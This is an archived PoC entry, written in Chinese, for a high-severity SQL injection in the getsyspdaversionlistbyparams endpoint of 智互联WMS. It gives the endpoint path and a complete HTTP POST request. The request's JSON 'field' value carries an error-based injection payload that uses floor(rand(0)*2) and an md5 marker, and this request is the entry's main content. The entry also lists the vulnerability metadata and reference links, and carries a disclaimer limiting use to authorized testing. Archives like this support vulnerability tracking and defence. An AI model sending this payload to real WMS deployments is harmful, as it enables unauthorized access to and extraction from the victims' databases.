---
title: 智互联WMS getsyspdaversionlistbyparams SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 智互联WMS
published: '2025-10-14'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1977995559730024448
biupoc_url: https://poc.biu.life/ti/C98TkaBRq53GA5BUr8OFYWsnv8s0Wy5JWs7vCPy7htSfXornmiexwrqoZ5giWydUi3qp9wgs-57j5PTv9yTrNtGqpBHxioFbkb8n85le_XLoUKpT
references:
- https://cn-sec.com/archives/5222410.html
- https://cn-sec.com/archives/5200118.html
- https://www.gm7.org/archives/96709
- https://www.gm7.org/archives/98458
- https://www.gm7.org/archives/98570
- https://www.gm7.org/archives/93180
- https://cn-sec.com/archives/tag/sql%E6%B3%A8%E5%85%A5
---

# 智互联WMS getsyspdaversionlistbyparams SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C98TkaBRq53GA5BUr8OFYWsnv8s0Wy5JWs7vCPy7htSfXornmiexwrqoZ5giWydUi3qp9wgs-57j5PTv9yTrNtGqpBHxioFbkb8n85le_XLoUKpT) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：智互联WMS
- **收录日期**：2025-10-14
- **PoC 状态**：Public

## 描述

智互联WMS getsyspdaversionlistbyparams SQL注入漏洞

## PoC

```http
POST /dapilc/restful/service/ilcwmsplus/ISysPdaVersionService/getsyspdaversionlistbyparams HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 223
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.86 Safari/537.36

{"condition":{"field":"createDate,(select/**/5422/**/from(select/**/count(*),concat(0x7e,md5(573137),0x7e,floor(rand(0)*2))x/**/from/**/information_schema.plugins/**/group/**/by/**/x)a)","order":"asc"},"current":1,"size":1}
```

独立文件：[`pocs/2025/2025_智互联wms-getsyspdaversionlistbyparams-sql注入漏洞.http`](../../pocs/2025/2025_智互联wms-getsyspdaversionlistbyparams-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1977995559730024448
- https://cn-sec.com/archives/5222410.html
- https://cn-sec.com/archives/5200118.html
- https://www.gm7.org/archives/96709
- https://www.gm7.org/archives/98458
- https://www.gm7.org/archives/98570
- https://www.gm7.org/archives/93180
- https://cn-sec.com/archives/tag/sql%E6%B3%A8%E5%85%A5
